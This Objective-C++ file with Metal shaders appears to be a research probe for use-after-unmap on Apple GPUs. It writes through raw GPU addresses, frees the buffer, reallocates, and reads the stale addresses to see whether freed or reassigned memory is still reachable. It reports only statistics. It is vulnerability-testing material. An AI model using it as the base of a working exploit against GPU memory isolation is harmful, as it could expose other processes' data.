#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#include <unistd.h>
#include <vector>

static NSString* const kD2AShader = @R"MSL(
#include <metal_stdlib>
using namespace metal;
kernel void da_store(const device uint64_t* addrs [[buffer(0)]],
                     constant uint32_t& baseValue [[buffer(1)]],
                     constant uint32_t& count [[buffer(2)]],
                     uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, (uint)(baseValue + tid), memory_order_relaxed);
}
kernel void da_load(const device uint64_t* addrs [[buffer(0)]],
                    constant uint32_t& count [[buffer(1)]],
                    device uint32_t* outVals [[buffer(2)]],
                    uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    outVals[tid] = atomic_fetch_add_explicit(p, (uint)0, memory_order_relaxed);
}
)MSL";

static NSString* RunAtomicSweepOne(id<MTLDevice> dev, id<MTLComputePipelineState> pS, id<MTLComputePipelineState> pL,
                                   uint32_t delayUs, uint32_t trials, uint32_t victimBytes) {
    uint32_t pages = victimBytes / 16384;
    id<MTLBuffer> addrBuf = [dev newBufferWithLength:pages*8 options:MTLResourceStorageModeShared];
    id<MTLBuffer> outBuf = [dev newBufferWithLength:pages*4 options:MTLResourceStorageModeShared];
    id<MTLCommandQueue> q = [dev newCommandQueue];

    auto runK = [&](bool store, uint32_t base, id<MTLBuffer> mapBuf) -> int {
        uint32_t c = pages;
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
        if (store) {
            [e setComputePipelineState:pS];
            [e setBuffer:addrBuf offset:0 atIndex:0];
            [e setBytes:&base length:4 atIndex:1];
            [e setBytes:&c length:4 atIndex:2];
        } else {
            [e setComputePipelineState:pL];
            [e setBuffer:addrBuf offset:0 atIndex:0];
            [e setBytes:&c length:4 atIndex:1];
            [e setBuffer:outBuf offset:0 atIndex:2];
        }
        if (mapBuf) [e useResource:mapBuf usage:(store ? MTLResourceUsageWrite : MTLResourceUsageRead)];
        [e dispatchThreads:MTLSizeMake(pages,1,1) threadsPerThreadgroup:MTLSizeMake(pages,1,1)];
        [e endEncoding];
        [cb commit];
        [cb waitUntilCompleted];
        return cb.status == MTLCommandBufferStatusCompleted ? 1 : 0;
    };

    uint64_t loadWarm = 0, loadB2 = 0, loadZero = 0, loadOther = 0;
    uint32_t vaMatchB2 = 0;
    for (uint32_t t = 0; t < trials; ++t) {
        uint32_t warmBase = 0xA1000000u | ((t & 0xFFF) << 4);
        std::vector<uint64_t> vas(pages, 0);
        uint64_t v0 = 0;
        {
            @autoreleasepool {
                id<MTLBuffer> v = [dev newBufferWithLength:victimBytes options:MTLResourceStorageModeShared];
                v0 = v.gpuAddress;
                for (uint32_t i = 0; i < pages; ++i) vas[i] = v0 + i*16384;
                memcpy(addrBuf.contents, vas.data(), pages*8);
                runK(true, warmBase, v);
                v = nil;
            }
        }
        if (delayUs > 0) usleep(delayUs);

        id<MTLBuffer> b2 = [dev newBufferWithLength:victimBytes options:MTLResourceStorageModeShared];
        uint32_t b2Base = 0xB2000000u | ((t & 0xFFF) << 4);
        volatile uint32_t* bp = (volatile uint32_t*)b2.contents;
        for (uint32_t i = 0; i < pages; ++i) bp[i*4096] = b2Base + i;
        if (b2.gpuAddress == v0) vaMatchB2++;

        memcpy(addrBuf.contents, vas.data(), pages*8);
        int lst = runK(false, 0, nil);
        uint32_t* o = (uint32_t*)outBuf.contents;
        for (uint32_t i = 0; i < pages; ++i) {
            uint32_t val = o[i];
            if (lst != 1) loadOther++;
            else if (val == warmBase + i) loadWarm++;
            else if (val == b2Base + i) loadB2++;
            else if (val == 0) loadZero++;
            else loadOther++;
        }
        b2 = nil;
    }
    uint64_t slots = (uint64_t)trials * pages;
    return [NSString stringWithFormat:@"ATOMIC delay=%uus size=%u slots=%llu | loadWarm=%llu(%.1f%%) loadB2=%llu loadZero=%llu loadOther=%llu | b2VAeqV=%u/%u",
        delayUs, victimBytes, (unsigned long long)slots, (unsigned long long)loadWarm, 100.0*loadWarm/slots,
        (unsigned long long)loadB2, (unsigned long long)loadZero, (unsigned long long)loadOther, vaMatchB2, trials];
}

extern "C" NSString* UATRunUnmapAtomicSweep(uint32_t victimBytes) {
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:kD2AShader options:nil error:&err];
        if (!lib) return [NSString stringWithFormat:@"MSL_ERR %@", err];
        id<MTLComputePipelineState> pS = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"da_store"] error:&err];
        id<MTLComputePipelineState> pL = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"da_load"] error:&err];
        if (!pS || !pL) return [NSString stringWithFormat:@"PSO_ERR %@", err];
        NSMutableString* out = [NSMutableString string];
        uint32_t delays[] = {0, 200, 1000, 10000};
        for (uint32_t d : delays) {
            [out appendString:RunAtomicSweepOne(dev, pS, pL, d, 100, victimBytes)];
            [out appendString:@"\n"];
        }
        return out;
    }
}
